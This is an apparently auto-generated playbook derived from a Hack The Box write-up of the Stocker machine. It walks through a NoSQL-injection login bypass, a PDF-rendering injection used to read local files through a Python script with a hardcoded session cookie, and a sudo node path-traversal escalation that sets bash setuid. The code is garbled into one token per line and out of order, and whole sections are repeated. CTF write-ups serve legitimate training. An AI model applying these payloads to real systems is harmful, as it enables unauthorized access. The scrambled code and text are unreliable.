# Stocker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-065268D2ACD5A900`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Stocker/htb-stocker-adhkr.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Stocker/htb-stocker-adhkr.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

We performed an NMAP on the machine’s IP to determine the status of its ports. Two open ports were identified, namely ssh and http. Figure 1: nmap-stocker We noticed that the domain stocker.htb exists on the http port, so we added it to our /etc/hosts file. Figure 2: etc/hosts Upon attempting to open the website, we didn’t find anything noteworthy on the domain stocker.htb. I suggest we seek another subdomain or subdirectory. For this, we can use GoBuster. 1 Figure 3: Website Figure 4: gobuster 2 We discovered an interesting subdomain, dev.stocker.htb. Don’t forget to add it to our /etc/hosts file.

## Concept

We performed an NMAP on the machine’s IP to determine the status of its ports. Two open ports were identified, namely ssh and http. Figure 1: nmap-stocker We noticed that the domain stocker.htb exists on the http port, so we added it to our /etc/hosts file. Figure 2: etc/hosts Upon attempting to open the website, we didn’t find anything noteworthy on the domain stocker.htb. I suggest we seek another subdomain or subdirectory. For this, we can use GoBuster. 1 Figure 3: Website Figure 4: gobuster 2 We discovered an interesting subdomain, dev.stocker.htb. Don’t forget to add it to our /etc/hosts file.

## Objective

Reproduce the documented solution for Stocker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Foothold
- User
- User (command 2)
- User (command 3)

## Tools

nmap, gobuster, burpsuite, python, file

## Phases

### exploitation: Foothold

Figure 5: dev page When checking the subdomain of dev.stocker.htb, it appeared to be just a standard login page. We should consult our authentication bypass list. We intercepted the login request using BurpSuite and then changed the post request content to the payload above. Also, don’t forget to switch the content type to json. We successfully bypassed the authentication! While examining the website’s functionality, I deduced that it’s a platform that allows users to add products and generate a

**Expected:** {
"username"
: {
"$ne"
:
},
"password"
: {
"$ne"
:
} }
null
null
...

document
.
write
(
window
.
location
)

...

...

### analysis: User

Now we need to use the LFI to find important files. I wrote a script that automates this payload-sending vulnerability. 7 Figure 10: Alt text 8 Figure 11: Alt text 9 10 With this code, we can easily check each file that we want using LFI. Trying all possibilities, I stumbled upon the file index.js in the folder /var/www/dev. I knew this folder as we saw above when checking the location of the current PDF file. 11 As we see, we got some credentials. Let’s try to connect using them through SSH and

```python
PyPDF2
import
requests
import
json
import
```

**Expected:** "description"
:
"It's a red cup."
,
"image"
:
"red-cup.jpg"
,
"price"
:
32
,
"currentStock"
:
4
,
"__v"
:
0
,
"amount"
:
1
}
{
"basket"
: [basket_item]}
return
...
read_pdf(file_path):
def
...
open
(file_path,
'rb'
)
f:
with
as
pdf
=
PyPDF2.PdfReader(f)
num_pages
=
len
(pdf.pages)
page
range
(num_pages):
for
in
text
=
pdf.pages[page].extract_text()
print
(
f"Page
{
page
+
1
}
:"
)
print
(text)
...
response_data
=
json.loads(response.text)
response_data.get(
'success'
):
if
order_id
=
response_data.get(
'orderId'
)
order_id:
if
print
(
f"Order ID:
{
order_id
}
"
)
order_response
=
get_order(order_id)
# print(order_response.status_code)
# print(order_response.text)
:
else
print
(
"Order ID not found in the response."
)
:
else
print
(
"Request was not successful."
)
...
__name__
==
"__main__"
:
if
main()

### analysis: User (command 2)

Now we need to use the LFI to find important files. I wrote a script that automates this payload-sending vulnerability. 7 Figure 10: Alt text 8 Figure 11: Alt text 9 10 With this code, we can easily check each file that we want using LFI. Trying all possibilities, I stumbled upon the file index.js in the folder /var/www/dev. I knew this folder as we saw above when checking the location of the current PDF file. 11 As we see, we got some credentials. Let’s try to connect using them through SSH and

```python
create_payload(file_path):
def
basket_item
=
{
"_id"
:
"638f116eeb060210cbd83a8d"
,
"title"
:
f""
,
```

**Expected:** "description"
:
"It's a red cup."
,
"image"
:
"red-cup.jpg"
,
"price"
:
32
,
"currentStock"
:
4
,
"__v"
:
0
,
"amount"
:
1
}
{
"basket"
: [basket_item]}
return
...
read_pdf(file_path):
def
...
open
(file_path,
'rb'
)
f:
with
as
pdf
=
PyPDF2.PdfReader(f)
num_pages
=
len
(pdf.pages)
page
range
(num_pages):
for
in
text
=
pdf.pages[page].extract_text()
print
(
f"Page
{
page
+
1
}
:"
)
print
(text)
...
response_data
=
json.loads(response.text)
response_data.get(
'success'
):
if
order_id
=
response_data.get(
'orderId'
)
order_id:
if
print
(
f"Order ID:
{
order_id
}
"
)
order_response
=
get_order(order_id)
# print(order_response.status_code)
# print(order_response.text)
:
else
print
(
"Order ID not found in the response."
)
:
else
print
(
"Request was not successful."
)
...
__name__
==
"__main__"
:
if
main()

### analysis: User (command 3)

Now we need to use the LFI to find important files. I wrote a script that automates this payload-sending vulnerability. 7 Figure 10: Alt text 8 Figure 11: Alt text 9 10 With this code, we can easily check each file that we want using LFI. Trying all possibilities, I stumbled upon the file index.js in the folder /var/www/dev. I knew this folder as we saw above when checking the location of the current PDF file. 11 As we see, we got some credentials. Let’s try to connect using them through SSH and

```python
send_request(payload, url
=
"http://dev.stocker.htb/api/order"
):
def
headers
=
{
"User-Agent"
:
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.134 Safari/537.36"
,
"Content-Type"
:
"application/json"
,
"Accept"
:
"*/*"
,
"Origin"
:
"http://dev.stocker.htb"
,
"Referer"
:
"http://dev.stocker.htb/stock"
,
"Accept-Encoding"
:
"gzip, deflate"
,
"Accept-Language"
:
"en-US,en;q=0.9"
,
"Cookie"
:
"connect.sid=s%3AIj-tid5zXvQui3O7Z6D3TOfACmaBP6ep.n4moNS1%2BIMV7UjehsIjyswPhHZfddgRxdTN7GLUPPRo"
,
"Connection"
:
"close"
}
response
=
requests.post(url, headers
=
headers, data
=
json.dumps(payload))
response
return
```

**Expected:** "description"
:
"It's a red cup."
,
"image"
:
"red-cup.jpg"
,
"price"
:
32
,
"currentStock"
:
4
,
"__v"
:
0
,
"amount"
:
1
}
{
"basket"
: [basket_item]}
return
...
read_pdf(file_path):
def
...
open
(file_path,
'rb'
)
f:
with
as
pdf
=
PyPDF2.PdfReader(f)
num_pages
=
len
(pdf.pages)
page
range
(num_pages):
for
in
text
=
pdf.pages[page].extract_text()
print
(
f"Page
{
page
+
1
}
:"
)
print
(text)
...
response_data
=
json.loads(response.text)
response_data.get(
'success'
):
if
order_id
=
response_data.get(
'orderId'
)
order_id:
if
print
(
f"Order ID:
{
order_id
}
"
)
order_response
=
get_order(order_id)
# print(order_response.status_code)
# print(order_response.text)
:
else
print
(
"Order ID not found in the response."
)
:
else
print
(
"Request was not successful."
)
...
__name__
==
"__main__"
:
if
main()

### analysis: Root

For root, as usual, we try to do sudo -l to check whether the current user has sudo access and to what command it has access. We can see that the node command can run as root. This is a pretty easy privilege escalation. The tricky part here is that the run script seems to have to be located inside the scripts folder, and we don’t have write access to it. Figure 13: Alt text So, what to do here? We can essentially crawl out of the scripts folder and then launch our script using ../.. Here is how

**Expected:** angoose@stocker:~$ sudo -l
Matching Defaults entries for angoose on stocker:
env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
...
User angoose may run the following commands on stocker:
(ALL) /usr/bin/node /usr/local/scripts/*.js
...
angoose@stocker:~$ touch exploit.js
...
require
(
'child_process'
)
.
execSync
(
'chmod u+s /bin/bash'
)
;
...
angoose@stocker:~$ sudo /usr/bin/node /usr/local/scripts/../../../home/angoose/exploit.js
angoose@stocker:~$ ls /bin/bash -la
--wS-w--wt 1 root root 1183448 Apr 18 2022 /bin/bash
...
/bin/bash -p

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Stocker/htb-stocker-adhkr.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Stocker/htb-stocker-adhkr.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
